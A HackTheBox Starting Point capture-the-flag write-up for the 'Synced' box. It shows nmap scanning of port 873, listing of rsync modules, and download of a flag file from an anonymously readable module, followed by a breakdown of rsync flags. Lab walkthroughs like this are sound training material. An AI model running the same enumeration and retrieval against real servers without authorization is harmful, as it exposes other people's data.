# Synced — HackTheBox Starting Point

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/starting-point-tier-0](https://imagitech.online/writeups/hackthebox/starting-point-tier-0)

Synced covers the `rsync` protocol, module enumeration, and unauthenticated file synchronization.

- **Target service:** Rsync daemon (`873/tcp`)
- **Key vulnerability:** An Rsync module allows anonymous read access, permitting arbitrary file retrieval without authentication.

## Enumeration

Scan the target for the Rsync daemon:

```bash
nmap -sV -sC -p 873 <TARGET_IP>
```

List available Rsync modules on the server:

```bash
rsync --list-only <TARGET_IP>::
```

Inspect the files within the exposed `public` module:

```bash
rsync --list-only <TARGET_IP>::public/
```

Example listing:

```text
drwxr-xr-x          4096 2022/10/24 18:02:23 .
-rw-r--r--            33 2022/10/24 17:32:03 flag.txt
```

## Exploitation

Download the flag file from the module:

```bash
rsync <TARGET_IP>::public/flag.txt .
```

Or copy with verbose output, archive preservation, and progress display:

```bash
rsync -avzP <TARGET_IP>::public/flag.txt .
```

Display the retrieved flag:

```bash
cat flag.txt
```

> [!NOTE]
> **Rsync Syntax Breakdown**
> - `::`: Indicates connection to an Rsync standalone daemon (not Rsync over SSH).
> - `public`: Name of the configured share/module on the remote daemon.
> - `-a`: Archive mode (preserves permissions, timestamps, symbolic links).
> - `-v`: Verbose output.
> - `-z`: Compress file data during transfer.
> - `-P`: Keeps partially transferred files and displays progress bar.

![Synced Pwned, 150 XP Earned](../../screenshots/synced-solved.png)
